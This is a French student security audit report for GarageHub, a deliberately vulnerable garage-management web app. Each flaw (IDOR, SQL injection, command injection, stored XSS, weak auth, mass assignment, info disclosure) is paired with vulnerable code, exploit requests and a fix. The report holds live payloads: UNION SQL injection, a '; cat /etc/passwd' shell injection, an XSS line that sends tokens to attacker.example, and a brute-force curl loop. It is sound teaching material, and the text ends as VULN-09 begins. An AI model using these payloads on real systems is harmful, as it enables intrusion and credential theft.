# Rapport d'audit sécurité — GarageHub

**Module :** Sécurité web avancée — Projet d'évaluation
**Auteur :** Mathis Oudin
**Date :** 2026-06-18

---

## 1. Présentation du projet

**GarageHub** est une mini-plateforme SaaS de gestion de garage automobile : un client peut consulter ses véhicules, suivre l'avancement de ses ordres de réparation et commenter les interventions ; un administrateur peut superviser l'ensemble des clients et de leurs ordres.

Le projet est livré en deux versions distinctes dans le même dépôt Git :

- **`vulnerable`** — version volontairement vulnérable, contenant 11 failles documentées (les 6 catégories obligatoires du sujet + 5 vulnérabilités optionnelles).
- **`secure`** — version corrigée. Chaque faille est traitée à la racine (pas de simple blocage de payload). La branche embarque également la pipeline DevSecOps automatisée.

L'objectif pédagogique est de démontrer le cycle complet de sécurité applicative : développement vulnérable → audit personnel → exploitation contrôlée → documentation → correction → sécurisation → pipeline DevSecOps.

## 2. Architecture de l'application

Stack technique volontairement simple pour focaliser l'évaluation sur la **logique** de sécurité plutôt que sur la complexité fonctionnelle :

| Couche       | Technologie                              |
| ------------ | ---------------------------------------- |
| Frontend     | Vue 3 + Vite + TypeScript + Tailwind     |
| API          | Express 5 + TypeScript (ESM)             |
| Persistance  | Prisma ORM + SQLite (fichier local)      |
| Auth         | JWT (HS256) + bcrypt (sur branche `secure`) |
| CI/CD        | GitHub Actions (`.github/workflows/security.yml`) |

```
projet-secu-web/
├── backend/                # API Express
│   ├── src/
│   │   ├── app.ts          # bootstrap Express, middlewares
│   │   ├── server.ts       # entrypoint
│   │   ├── routes/         # auth, users, vehicles, orders, search, diagnostic, debug, config
│   │   ├── middleware/     # auth (vérification JWT)
│   │   └── lib/            # prisma, auth, sanitize (secure)
│   └── prisma/             # schema + seed
├── frontend/               # SPA Vue 3
│   └── src/
│       ├── views/          # Login, Dashboard, Orders, Vehicles, Profile, Admin, Diagnostic, Search
│       ├── components/     # CommentList, OrderCard, ...
│       └── lib/            # api (fetch wrapper), auth (session storage), types
├── .github/workflows/
│   └── security.yml        # Pipeline DevSecOps (SAST, SCA, secret scan, DAST)
├── screenshots/            # Preuves d'exploitation par vulnérabilité
├── README.md
├── SECURITY_AUDIT.md       # ce rapport
└── DEVSECOPS.md            # rapport détaillé de la pipeline (TP Partie 4)
```

**Flux d'authentification :** login → backend retourne un JWT signé HS256 → le frontend stocke le token dans `localStorage` et l'envoie en `Authorization: Bearer …` sur chaque appel API.

**Rôles :**
- `user` — accède uniquement à ses propres ressources (véhicules, ordres de réparation, profil).
- `admin` — accède à toutes les ressources et aux endpoints admin (`GET /api/users`).

## 3. Installation et lancement

### Prérequis

- Node.js 20+
- npm

### Installation

```bash
# Depuis la racine du projet
npm install
npm run install:all
```

### Configuration

**Backend** (`backend/.env`) — copier `backend/.env.example` :

```bash
DATABASE_URL="file:./dev.db"
PORT=4000
# Sur la branche secure, JWT_SECRET et CORS_ORIGINS sont OBLIGATOIRES :
JWT_SECRET=change-me-to-a-long-random-string
CORS_ORIGINS=http://localhost:3000
```

**Frontend** (`frontend/.env.local`) — copier `frontend/.env.example` :

```bash
VITE_API_URL=http://localhost:4000
```

### Base de données

```bash
npm run db:push     # crée le schéma SQLite
npm run db:seed     # insère les comptes de test + véhicules + ordres
```

### Démarrer l'application

```bash
npm run dev         # lance backend (:4000) et frontend (:3000) en parallèle
```

### Comptes de test

| Email              | Mot de passe   | Rôle  |
| ------------------ | -------------- | ----- |
| `user1@test.local` | `Password123!` | user  |
| `user2@test.local` | `Password123!` | user  |
| `admin@test.local` | `Admin123!`    | admin |

### Tester la branche vulnerable

```bash
git checkout vulnerable
npm run install:all && npm run db:reset && npm run dev
```

Les payloads et requêtes d'exploitation pour chaque vulnérabilité sont documentés dans la section 6 et dans `screenshots/`.

### Tester la branche sécurisée

```bash
git checkout secure
npm run install:all && npm run db:reset && npm run dev
```

Rejouer les mêmes payloads doit retourner `400 / 403 / 404 / 429` selon la faille.

## 4. Organisation Git

Le dépôt suit la convention attendue par le sujet :

| Branche      | Rôle                                                                           |
| ------------ | ------------------------------------------------------------------------------ |
| `main`       | Point d'entrée — README + baseline.                                            |
| `vulnerable` | Version vulnérable. Chaque commit ajoute une faille avec un message explicite. |
| `secure`     | Version corrigée + pipeline DevSecOps. Chaque commit corrige une faille.       |

**Convention de commit** (Conventional Commits) :

- `feat(vuln): add intentional XSS on order comments`
- `feat(vuln): expose stack trace on /api/debug/error`
- `fix(authz): enforce ownership on order endpoint`
- `fix(xss): sanitize comments before rendering`
- `fix(api): prevent mass assignment on user update`
- `chore(ci): add security pipeline`

L'historique permet une lecture diff-par-diff de chaque correction depuis la branche `secure`.

## 5. Liste des vulnérabilités intégrées

La branche `vulnerable` contient **11 vulnérabilités** distinctes — les 6 catégories obligatoires du sujet, plus 5 vulnérabilités optionnelles fréquentes en pentest web/API.

| #   | Vulnérabilité                                                  | Catégorie OWASP        | Endpoint / zone                                           | Criticité |
| --- | -------------------------------------------------------------- | ---------------------- | --------------------------------------------------------- | --------- |
| V1  | IDOR sur la consultation d'ordre de réparation                 | OWASP A01 / API1:2023  | `GET /api/orders/:id`                                     | Élevée    |
| V2  | Broken Access Control sur les utilisateurs                     | OWASP A01 / API1:2023  | `GET /api/users`, `GET/PUT /api/users/:id`                | Critique  |
| V3  | SQL Injection (raw query concaténée)                           | OWASP A03 / API8:2023  | `GET /api/search?q=`                                      | Critique  |
| V4  | Command Injection (shell `exec`)                               | OWASP A03              | `POST /api/diagnostic/ping`                               | Critique  |
| V5  | XSS Stocké sur les commentaires d'intervention                 | OWASP A03              | `CommentList.vue` (`v-html`)                              | Élevée    |
| V6  | Authentification faible (password en clair, user enum, no RL)  | OWASP A07 / API2:2023  | `POST /api/auth/login`                                    | Critique  |
| V7  | Mass Assignment / élévation de privilèges                      | OWASP A01 / API6:2023  | `PUT /api/auth/me`, `PUT /api/users/:id`                  | Critique  |
| V8  | Information Disclosure (stack trace + config interne)          | OWASP A05 / API8:2023  | `GET /api/debug/error`, `GET /api/config/public`          | Moyenne   |
| V9  | JWT mal sécurisé + secrets en dur                              | OWASP A02 / A05        | `backend/src/lib/auth.ts`                                 | Critique  |
| V10 | CORS dangereux (`origin: true` + `credentials: true`)          | OWASP A05 / API8:2023  | `backend/src/app.ts`                                      | Élevée    |
| V11 | Token JWT stocké en `localStorage`                             | OWASP A07              | `frontend/src/lib/auth.ts`                                | Moyenne   |

**Couverture du sujet :**

| Catégorie obligatoire             | Vulnérabilités couvrantes |
| --------------------------------- | ------------------------- |
| Broken Access Control / IDOR      | V1, V2                    |
| Injection                         | V3, V4                    |
| XSS                               | V5                        |
| Authentification faible           | V6                        |
| Mass Assignment                   | V7                        |
| Security Misconfiguration / Info Disclosure | V8, V9, V10     |

Toutes les vulnérabilités sont **volontaires**, **non destructives**, **exploitables localement** et **documentées** ci-dessous.

## 6. Audit détaillé des vulnérabilités

> Convention des preuves : les requêtes/réponses HTTP brutes sont incluses inline dans chaque fiche. Des captures complémentaires (navigateur / Burp Suite) sont disponibles dans `screenshots/vuln-XX-*.md`.

---

### VULN-01 — IDOR sur la consultation d'un ordre de réparation

**Type :** Broken Access Control / IDOR / BOLA — OWASP A01:2021, API1:2023
**Endpoint concerné :** `GET /api/orders/:id`
**Fichier :** `backend/src/routes/orders.ts`

**Description**
L'endpoint permet à un utilisateur authentifié de récupérer un ordre de réparation par son identifiant numérique. Le backend ne vérifie pas que l'ordre appartient à l'utilisateur connecté. Un `user1` peut donc lire l'ordre d'un `user2` en modifiant simplement l'identifiant dans l'URL.

**Cause technique**
La requête Prisma utilise uniquement l'identifiant transmis par le client, sans contrainte sur `userId` :

```ts
// vulnerable — backend/src/routes/orders.ts
ordersRouter.get("/:id", requireAuth, async (req, res) => {
  const order = await prisma.repairOrder.findUnique({
    where: { id: Number(req.params.id) },
    include: { user: true, vehicle: true, comments: { include: { user: true } } }
  });
  if (!order) {
    res.status(404).json({ message: "Order not found" });
    return;
  }
  res.json(order); // aucun check ownership
});
```

**Exploitation**

```http
GET /api/orders/2 HTTP/1.1
Host: localhost:4000
Authorization: Bearer <jwt_user1>
```

L'ordre `id=2` appartient à `user2` (cf. seed). La requête réussit malgré tout.

**Preuve (réponse vulnérable, status 200)**

```json
{
  "id": 2,
  "userId": 2,
  "vehicleId": 2,
  "title": "Révision 60 000 km",
  "description": "Vidange, filtres, plaquettes avant",
  "status": "in_progress",
  "totalPrice": 420.0,
  "user": { "id": 2, "email": "user2@test.local", "displayName": "Lila Bernard" },
  "vehicle": { "id": 2, "plateNumber": "FX-902-RB" }
}
```

**Impact**
- Fuite d'historique d'interventions et de données personnelles (nom, email, plaque) appartenant à d'autres clients.
- Manquement RGPD (article 32 — confidentialité des données).
- Perte de confiance utilisateur si découverte.

**Criticité :** Élevée

**Correction appliquée** (`secure`)
Vérification d'ownership directement dans le handler — un user non-propriétaire reçoit `404` (et non `403`, afin de ne pas révéler l'existence d'une ressource lui appartenant pas) :

```ts
// secure — backend/src/routes/orders.ts
const order = await prisma.repairOrder.findUnique({ where: { id }, include: { /* ... */ } });
if (!order) { res.status(404).json({ message: "Order not found" }); return; }
if (order.userId !== req.user!.id && !req.user!.isAdmin) {
  res.status(404).json({ message: "Order not found" });
  return;
}
res.json(order);
```

**Validation après correction**
La même requête authentifiée avec le token de `user1` retourne désormais :

```http
HTTP/1.1 404 Not Found
Content-Type: application/json

{ "message": "Order not found" }
```

L'admin conserve l'accès à tous les ordres (cas légitime).

---

### VULN-02 — Broken Access Control sur les utilisateurs

**Type :** Broken Access Control — OWASP A01:2021, API1:2023
**Endpoints concernés :** `GET /api/users`, `GET /api/users/:id`, `PUT /api/users/:id`
**Fichier :** `backend/src/routes/users.ts`

**Description**
Trois failles cumulées :
1. `GET /api/users` retourne la liste complète des utilisateurs (avec hash de password sur la branche vulnerable) à tout user authentifié — alors que c'est un endpoint admin.
2. `GET /api/users/:id` retourne n'importe quel user avec ses véhicules et ordres.
3. `PUT /api/users/:id` permet de modifier n'importe quel user (combiné à V7, on s'auto-promeut admin).

**Cause technique**
Aucun check de rôle ni d'ownership :

```ts
// vulnerable — backend/src/routes/users.ts
usersRouter.get("/", requireAuth, async (_req, res) => {
  const users = await prisma.user.findMany({ orderBy: { createdAt: "desc" } });
  res.json(users); // tous les champs retournés, y compris passwordHash
});

usersRouter.put("/:id", requireAuth, async (req, res) => {
  const user = await prisma.user.update({
    where: { id: Number(req.params.id) },
    data: req.body          // mass assignment + cible arbitraire
  });
  res.json(user);
});
```

**Exploitation**

Lister tous les users en tant que `user1` (non-admin) :

```http
GET /api/users HTTP/1.1
Authorization: Bearer <jwt_user1>
```

Réponse vulnérable (status 200) — extrait :

```json
[
  { "id": 1, "email": "user1@test.local", "passwordHash": "Password123!", "isAdmin": false, "role": "user" },
  { "id": 2, "email": "user2@test.local", "passwordHash": "Password123!", "isAdmin": false, "role": "user" },
  { "id": 3, "email": "admin@test.local", "passwordHash": "Admin123!",    "isAdmin": true,  "role": "admin" }
]
```

Promouvoir `user1` admin via `PUT /api/users/1` (voir aussi VULN-07) :

```http
PUT /api/users/1 HTTP/1.1
Authorization: Bearer <jwt_user1>
Content-Type: application/json

{ "isAdmin": true, "role": "admin" }
```

**Impact**
- Fuite intégrale de la table users (avec mots de passe en clair — couplage avec V6).
- Élévation de privilèges horizontale (`PUT /users/:id` sur un autre user) et verticale (`isAdmin: true`).
- Compromission totale du multi-tenant.

**Criticité :** Critique

**Correction appliquée** (`secure`)

```ts
// secure — backend/src/routes/users.ts
usersRouter.get("/", requireAuth, async (req, res) => {
  if (!req.user!.isAdmin) {
    res.status(403).json({ message: "Forbidden" });
    return;
  }
  const users = await prisma.user.findMany({ orderBy: { createdAt: "desc" } });
  res.json(users.map(sanitizeUser));   // sanitizeUser retire passwordHash + internalNote
});

usersRouter.put("/:id", requireAuth, async (req, res) => {
  const id = Number(req.params.id);
  if (id !== req.user!.id && !req.user!.isAdmin) {
    res.status(404).json({ message: "Not found" });
    return;
  }
  const { displayName, phone } = req.body ?? {};   // whitelist (cf. VULN-07)
  const data: Record<string, string> = {};
  if (typeof displayName === "string") data.displayName = displayName;
  if (typeof phone === "string") data.phone = phone;
  const user = await prisma.user.update({ where: { id }, data });
  res.json(sanitizeUser(user));
});
```

**Validation après correction**
- `GET /api/users` avec token user → `403 Forbidden`.
- `GET /api/users/2` avec token de `user1` → `404 Not Found`.
- `PUT /api/users/1` avec payload `{ isAdmin: true }` → champ ignoré (non whitelisté), l'utilisateur reste `user`.

---

### VULN-03 — SQL Injection sur la recherche d'interventions

**Type :** Injection — OWASP A03:2021, API8:2023
**Endpoint concerné :** `GET /api/search?q=`
**Fichier :** `backend/src/routes/search.ts`

**Description**
La route de recherche concatène directement la valeur du paramètre `q` dans une requête SQL brute exécutée via `prisma.$queryRawUnsafe`. Cela permet à l'attaquant d'altérer la structure de la requête (UNION, sous-requêtes, désactivation des conditions, etc.).

**Cause technique**

```ts
// vulnerable — backend/src/routes/search.ts
searchRouter.get("/", requireAuth, async (req, res) => {
  const q = String(req.query.q || "");
  const rows = await prisma.$queryRawUnsafe(
    "SELECT RepairOrder.id, RepairOrder.title, RepairOrder.description, RepairOrder.status, RepairOrder.totalPrice, Vehicle.plateNumber " +
    "FROM RepairOrder LEFT JOIN Vehicle ON Vehicle.id = RepairOrder.vehicleId " +
    "WHERE RepairOrder.title LIKE '%" + q + "%' OR RepairOrder.description LIKE '%" + q + "%' " +
    "ORDER BY RepairOrder.createdAt DESC"
  );
  res.json(rows);
});
```

**Exploitation**

Payload boolean-based qui retourne TOUS les ordres (y compris ceux des autres utilisateurs) :

```http
GET /api/search?q=%25%27%20OR%20%271%27%3D%271 HTTP/1.1
Authorization: Bearer <jwt_user1>
```

Soit `q = %' OR '1'='1` une fois décodé.

Payload UNION pour exfiltrer la table `User` (SQLite) :

```http
GET /api/search?q=%27%20UNION%20SELECT%20id%2C%20email%2C%20passwordHash%2C%20role%2C%20%270%27%2C%20null%20FROM%20User%20--%20 HTTP/1.1
Authorization: Bearer <jwt_user1>
```

Soit : `' UNION SELECT id, email, passwordHash, role, '0', null FROM User -- `.

**Preuve (réponse vulnérable, status 200)** — extrait de l'UNION :

```json
[
  { "id": 1, "title": "user1@test.local", "description": "Password123!", "status": "user", "totalPrice": 0, "plateNumber": null },
  { "id": 3, "title": "admin@test.local", "description": "Admin123!",    "status": "admin", "totalPrice": 0, "plateNumber": null }
]
```

**Impact**
- Lecture intégrale de la base (table `User`, `Comment`, etc.).
- Possibilité d'écriture / suppression via `; UPDATE` ou `; DELETE` selon le driver et la version SQLite.
- Compromission totale de la confidentialité des données.

**Criticité :** Critique

**Correction appliquée** (`secure`)

Remplacement de la raw query par un `findMany` Prisma typé, qui paramètre automatiquement les valeurs et empêche toute interprétation SQL du contenu utilisateur. On ajoute aussi : un ownership filter, un `select` explicite (limite les colonnes retournées), une limite de longueur de `q`, et un `take: 50` :

```ts
// secure — backend/src/routes/search.ts
const q = String(req.query.q ?? "").trim().slice(0, 100);
const ownership = req.user!.isAdmin ? {} : { userId: req.user!.id };
const rows = await prisma.repairOrder.findMany({
  where: {
    ...ownership,
    OR: [{ title: { contains: q } }, { description: { contains: q } }]
  },
  select: {
    id: true, title: true, description: true, status: true, totalPrice: true,
    vehicle: { select: { plateNumber: true } }
  },
  orderBy: { createdAt: "desc" },
  take: 50
});
```

**Validation après correction**

```http
GET /api/search?q=%27%20UNION%20SELECT%201%2C2%2C3%2C4%2C5%2C6%20--%20 HTTP/1.1
Authorization: Bearer <jwt_user1>
```

Retourne `[]` (aucune ligne ne contient littéralement la chaîne `' UNION SELECT…`). L'ownership est appliqué : `user1` ne voit que ses propres ordres.

---

### VULN-04 — Command Injection sur l'outil de diagnostic

**Type :** Injection — OWASP A03:2021
**Endpoint concerné :** `POST /api/diagnostic/ping`
**Fichier :** `backend/src/routes/diagnostic.ts`

**Description**
L'outil de diagnostic réseau exécute la commande `ping` avec un host fourni par l'utilisateur, **via le shell** (`exec`), sans aucune validation. Les méta-caractères du shell (`;`, `&&`, `|`, backticks, `$()`) sont interprétés.

**Cause technique**

```ts
// vulnerable — backend/src/routes/diagnostic.ts
diagnosticRouter.post("/ping", requireAuth, async (req, res) => {
  const host = String(req.body.host || "127.0.0.1");
  const command = process.platform === "win32" ? `ping -n 1 ${host}` : `ping -c 1 ${host}`;
  exec(command, { timeout: 5000 }, (error, stdout, stderr) => {
    res.json({ command, output: stdout, error: error ? String(error) : "", stderr });
  });
});
```

**Exploitation**

Payload qui exécute un second binaire (`id`, `whoami`, lecture de fichier) :

```http
POST /api/diagnostic/ping HTTP/1.1
Authorization: Bearer <jwt_user1>
Content-Type: application/json

{ "host": "127.0.0.1; cat /etc/passwd" }
```

**Preuve (réponse vulnérable, status 200)** — extrait :

```json
{
  "command": "ping -c 1 127.0.0.1; cat /etc/passwd",
  "output": "PING 127.0.0.1 ... 64 bytes from 127.0.0.1: icmp_seq=0 ttl=64 time=0.057 ms\nroot:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n...",
  "error": "",
  "stderr": ""
}
```

**Impact**
- Exécution de code arbitraire **côté serveur** sous l'identité du process Node (RCE).
- Lecture de fichiers sensibles (`/etc/passwd`, `backend/.env`, base SQLite).
- Pivot vers le système hôte, exfiltration de secrets, installation de backdoor.
- **La criticité réelle est aussi haute que possible** dans un contexte web.

**Criticité :** Critique

**Correction appliquée** (`secure`)

Deux corrections combinées :
1. Remplacement de `exec` par **`execFile`** — qui prend les arguments comme un tableau, **sans interprétation shell**.
2. Validation stricte du host via une **regex whitelist** (caractères alphanumériques, `.`, `_`, `-`, longueur ≤ 253).

```ts
// secure — backend/src/routes/diagnostic.ts
const HOST_REGEX = /^[a-zA-Z0-9._-]{1,253}$/;

diagnosticRouter.post("/ping", requireAuth, async (req, res) => {
  const host = String(req.body?.host ?? "");
  if (!HOST_REGEX.test(host)) {
    res.status(400).json({ message: "Invalid host" });
    return;
  }
  const args = process.platform === "win32" ? ["-n", "1", host] : ["-c", "1", host];
  execFile("ping", args, { timeout: 5000 }, (error, stdout) => {
    res.json({ ok: !error, output: stdout });
  });
});
```

**Validation après correction**

```http
POST /api/diagnostic/ping
{ "host": "127.0.0.1; cat /etc/passwd" }
```

→ `400 Bad Request` `{ "message": "Invalid host" }` (rejeté par la regex).

Un host légitime (`127.0.0.1`, `example.com`) fonctionne normalement.

---

### VULN-05 — XSS Stocké sur les commentaires d'intervention

**Type :** Cross-Site Scripting (Stored) — OWASP A03:2021
**Endpoint concerné :** soumission `POST /api/orders/:id/comments` + rendu `CommentList.vue`
**Fichier :** `frontend/src/components/CommentList.vue`

**Description**
Les commentaires ajoutés sur un ordre de réparation sont rendus côté Vue avec `v-html` au lieu de l'interpolation `{{ … }}`. Le contenu HTML/JS soumis par n'importe quel utilisateur est exécuté dans le navigateur de **tous les utilisateurs** qui consultent l'ordre — typiquement un autre client + l'admin.

**Cause technique**

```vue
<!-- vulnerable — frontend/src/components/CommentList.vue -->
<div class="text-sm text-slate-800" v-html="comment.content"></div>
```

**Exploitation**

1. Se connecter en tant que `user1`, ouvrir n'importe quel ordre lui appartenant.
2. Soumettre un commentaire avec le payload suivant :

```
<img src=x onerror="fetch('http://attacker.example/steal?token='+localStorage.getItem('garagehub_token'))">
```

Requête HTTP correspondante :

```http
POST /api/orders/1/comments HTTP/1.1
Authorization: Bearer <jwt_user1>
Content-Type: application/json

{ "content": "<img src=x onerror=\"fetch('http://attacker.example/steal?token='+localStorage.getItem('garagehub_token'))\">" }
```

3. À chaque ouverture de l'ordre par un autre utilisateur (admin lors d'une consultation, autre client si IDOR exploité via V1), le JS exécute la requête sortante avec le token de la victime.

**Couplage avec V11 (token en `localStorage`)** : le payload `localStorage.getItem('garagehub_token')` réussit parce que le token est accessible au JS. Si le token était en cookie `HttpOnly`, le JS ne pourrait pas le lire.

**Preuve**
Voir `screenshots/vuln-05-xss-stored.md` pour le payload complet, la requête de stockage, la requête sortante observée dans l'onglet Network, et le token volé décodé sur jwt.io.

**Impact**
- Vol de session de **tous les utilisateurs** consultant l'ordre (chainage XSS + localStorage).
- Defacement de l'interface.
- Action arbitraire en tant que l'admin (s'il consulte) : création/modification de ressources, escalade vers compromission totale.

**Criticité :** Élevée

**Correction appliquée** (`secure`)

Remplacement de `v-html` par l'interpolation `{{ … }}` (échappement HTML automatique par Vue) + `white-space: pre-wrap` pour conserver les sauts de ligne :

```vue
<!-- secure — frontend/src/components/CommentList.vue -->
<p class="whitespace-pre-wrap text-sm text-slate-800">{{ comment.content }}</p>
```

Défense en profondeur :
- Backend : longueur de `content` limitée à 2000 caractères, type vérifié (`typeof content === "string"`).
- Helmet pose une CSP stricte (`default-src 'none'`), bloquant les `fetch` sortants vers `attacker.example` même en cas de bug futur.

**Validation après correction**
Le même payload `<img src=x onerror=…>` est désormais affiché **littéralement** comme texte, sans exécution.

---

### VULN-06 — Authentification faible

**Type :** Identification & Authentication Failures — OWASP A07:2021, API2:2023
**Endpoint concerné :** `POST /api/auth/login`
**Fichier :** `backend/src/routes/auth.ts`

**Description**
Trois faiblesses cumulées :

1. **Mots de passe stockés en clair** — la comparaison `user.passwordHash !== password` confirme que la colonne stocke le mot de passe en clair (cf. seed). Une fuite de la table `User` (par exemple via V3 SQL Injection ou V2 listing) compromet immédiatement tous les comptes.
2. **User enumeration** — deux messages d'erreur distincts (`"Email not found"` vs `"Incorrect password"`) révèlent si un email existe en base.
3. **Pas de rate limiting** — possibilité de brute force illimitée.

**Cause technique**

```ts
// vulnerable — backend/src/routes/auth.ts
authRouter.post("/login", async (req, res) => {
  const { email, password } = req.body;
  const user = await prisma.user.findUnique({ where: { email } });
  if (!user) { res.status(401).json({ message: "Email not found" }); return; }
  if (user.passwordHash !== password) {
    res.status(401).json({ message: "Incorrect password" });
    return;
  }
  const token = signToken({ id: user.id, email: user.email, role: user.role, isAdmin: user.isAdmin });
  res.json({ token, user });
});
```

**Exploitation**

User enumeration :

```bash
curl -s -X POST http://localhost:4000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@test.local","password":"x"}'
# → {"message":"Incorrect password"}    ← email existe

curl -s -X POST http://localhost:4000/api/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"ghost@test.local","password":"x"}'
# → {"message":"Email not found"}       ← email n'existe pas
```

Brute force (aucun rate limit) :

```bash
for pwd in $(cat top-1000-passwords.txt); do
  curl -s -X POST http://localhost:4000/api/auth/login \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"admin@test.local\",\"password\":\"$pwd\"}" \
    | grep -v "Incorrect password" && echo "FOUND: $pwd" && break
done
```

**Impact**
- Compromission massive en cas de fuite DB (mots de passe lisibles directement).
- Listing fiable des emails utilisateurs (phishing ciblé, spam, énumération).
- Compromission de compte en quelques minutes par brute force.

**Criticité :** Critique

**Correction appliquée** (`secure`)

```ts
// secure — backend/src/routes/auth.ts
const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 10,
  message: { message: "Too many login attempts, retry later." }
});

authRouter.post("/login", loginLimiter, async (req, res) => {
  const { email, password } = req.body ?? {};
  if (typeof email !== "string" || typeof password !== "string") {
    res.status(400).json({ message: "Invalid credentials" });
    return;
  }
  const user = await prisma.user.findUnique({ where: { email } });
  const ok = user ? await bcrypt.compare(password, user.passwordHash) : false;
  if (!user || !ok) {
    res.status(401).json({ message: "Invalid credentials" });   // message unique
    return;
  }
  const token = signToken({ id: user.id, email: user.email, role: user.role, isAdmin: user.isAdmin });
  res.json({ token, user: sanitizeUser(user) });
});
```

- `bcrypt.compare` — les passwords sont hashés en base via `bcrypt.hash` dans le seed (`prisma/seed.ts`, cost factor 10).
- Message unique pour les deux cas d'échec → bloque l'énumération.
- `express-rate-limit` : 10 tentatives / 15 min / IP → bloque le brute force.
- JWT `expiresIn: "1h"` (cf. VULN-09) limite la fenêtre d'usage d'un token volé.

**Validation après correction**
- 10 logins échoués depuis la même IP → `429 Too Many Requests`.
- Email inexistant ET mot de passe faux retournent **le même** `401 { "message": "Invalid credentials" }`.
- Bcrypt rend le brute force hors-ligne d'un hash volé très coûteux (~200ms/essai avec cost 10).

---

### VULN-07 — Mass Assignment / élévation de privilèges

**Type :** Broken Object Property Level Authorization — OWASP A01 / API6:2023
**Endpoints concernés :** `PUT /api/auth/me`, `PUT /api/users/:id`
**Fichier :** `backend/src/routes/auth.ts`, `backend/src/routes/users.ts`

**Description**
Les deux endpoints de mise à jour passent **l'intégralité du `req.body`** à Prisma sans whitelist. Un utilisateur peut donc modifier ses propres champs `role`, `isAdmin`, voire ceux d'un autre user (couplé à V2).

**Cause technique**

```ts
// vulnerable — backend/src/routes/auth.ts
authRouter.put("/me", requireAuth, async (req, res) => {
  const user = await prisma.user.update({
    where: { id: req.user!.id },
    data: req.body                // tous les champs du body sont écrits
  });
  res.json(user);
});
```

**Exploitation**

L'utilisateur `user1` (non-admin) s'auto-promeut :

```http
PUT /api/auth/me HTTP/1.1
Authorization: Bearer <jwt_user1>
Content-Type: application/json

{ "displayName": "User1", "isAdmin": true, "role": "admin" }
```

**Preuve (réponse vulnérable, status 200)** :

```json
{
  "id": 1,
  "email": "user1@test.local",
  "displayName": "User1",
  "role": "admin",
  "isAdmin": true,
  "phone": null,
  "createdAt": "2026-06-18T...",
  "updatedAt": "2026-06-18T..."
}
```

Pour matérialiser les privilèges admin sur la session, le user **doit se relogger** (le JWT existant porte encore `isAdmin: false`). Avec V6 sans rate-limit ni durée de vie courte, c'est immédiat.

**Impact**
- Élévation de privilèges immédiate (user → admin).
- Combinée à V2 : modification arbitraire d'autres comptes (changer leur email pour les bloquer, leur retirer admin, etc.).
- Combinée à V3 SQLi : modification du `passwordHash` d'un user cible.

**Criticité :** Critique

**Correction appliquée** (`secure`)

Whitelist explicite — seuls `displayName` et `phone` sont acceptés, et leur type est vérifié :

```ts
// secure — backend/src/routes/auth.ts
authRouter.put("/me", requireAuth, async (req, res) => {
  const { displayName, phone } = req.body ?? {};
  const data: Record<string, string> = {};
  if (typeof displayName === "string") data.displayName = displayName;
  if (typeof phone === "string") data.phone = phone;
  const user = await prisma.user.update({ where: { id: req.user!.id }, data });
  res.json(sanitizeUser(user));
});
```

Même pattern sur `PUT /api/users/:id` + check d'ownership (cf. VULN-02).

**Validation après correction**

```http
PUT /api/auth/me
{ "isAdmin": true, "role": "admin" }
```

→ `200 OK`, mais la réponse confirme `"isAdmin": false, "role": "user"`. Les champs interdits sont silencieusement ignorés (politique whitelist par défaut sûre — alternative : retourner `400` sur champ inconnu).

---

### VULN-08 — Information Disclosure (stack trace + config interne)

**Type :** Security Misconfiguration — OWASP A05:2021, API8:2023
**Endpoints concernés :** `GET /api/debug/error`, `GET /api/config/public`, retours d'erreur du middleware d'auth
**Fichiers :** `backend/src/routes/debug.ts`, `backend/src/routes/config.ts`, `backend/src/middleware/auth.ts`

**Description**
Trois sources de fuite cumulées :

1. **`GET /api/debug/error`** retourne la stack trace complète, `cwd`, `node version` — accessible **sans authentification**. Endpoint laissé en place "pour le débogage", visible publiquement.
2. **`GET /api/config/public`** expose `environment`, `debug: true`, `tokenStorage: "localStorage"`, `databaseProvider`, `apiBaseUrl` — un attaquant cartographie l'application sans effort.
3. **Middleware d'auth** : sur un JWT invalide, retourne `{ message: "Invalid token", detail: String(error) }` — `detail` peut révéler la raison (signature invalide vs expirée) → fuite de l'algo signature.

**Cause technique**

```ts
// vulnerable — backend/src/routes/debug.ts
debugRouter.get("/error", (_req, res) => {
  try { throw new Error("GarageHub debug route failure"); }
  catch (error) {
    const err = error as Error;
    res.status(500).json({
      name: err.name, message: err.message, stack: err.stack,
      cwd: process.cwd(), node: process.version
    });
  }
});

// vulnerable — backend/src/routes/config.ts
configRouter.get("/public", (_req, res) => {
  res.json({
    appName: "GarageHub",
    environment: process.env.NODE_ENV || "development",
    debug: true,
    authMode: "jwt",
    tokenStorage: "localStorage",
    version: "1.0.0",
    databaseProvider: "sqlite",
    apiBaseUrl: "http://localhost:4000"
  });
});
```

**Exploitation**

```bash
curl http://localhost:4000/api/debug/error
curl http://localhost:4000/api/config/public
```

**Preuve (réponse vulnérable `/debug/error`)** :

```json
{
  "name": "Error",
  "message": "GarageHub debug route failure",
  "stack": "Error: GarageHub debug route failure\n    at /Users/maoudin/.../routes/debug.ts:6:11\n    at Layer.handle ...",
  "cwd": "/Users/maoudin/Desktop/Developer/eemi/cours/secu/projet-secu-web/backend",
  "node": "v20.11.1"
}
```

**Impact**
- Cartographie du serveur (chemin absolu de l'app, version Node) facilitant la corrélation avec des CVE.
- Confirmation du stockage du token (`localStorage`) → vecteur XSS direct.
- Aide à l'attaquant pour prioriser ses payloads (SQLite → injection SQLite-specific).

**Criticité :** Moyenne

**Correction appliquée** (`secure`)

```ts
// secure — backend/src/routes/debug.ts
debugRouter.get("/error", (_req, res) => {
  res.status(404).json({ message: "Not found" });    // endpoint neutralisé
});

// secure — backend/src/routes/config.ts
configRouter.get("/public", (_req, res) => {
  res.json({ appName: "GarageHub", authMode: "jwt" });    // strict minimum
});

// secure — backend/src/middleware/auth.ts
catch { res.status(401).json({ message: "Invalid token" }); }    // pas de detail

// secure — backend/src/app.ts
app.use((err, _req, res, _next) => {
  console.error("[error]", err);
  res.status(500).json({ message: "Internal error" });    // erreur générique
});
app.disable("x-powered-by");
```

**Validation après correction**
- `GET /api/debug/error` → `404 Not Found` `{ "message": "Not found" }`.
- `GET /api/config/public` → ne révèle plus rien d'exploitable.
- Une exception côté serveur renvoie `500 { "message": "Internal error" }` (log côté serveur conservé).

---

### VULN-09 — JWT mal sécurisé + secrets en dur dans le code

**Type :** Cryptographic Failures + Identification Failures — OWASP A02:2021, A05:2021
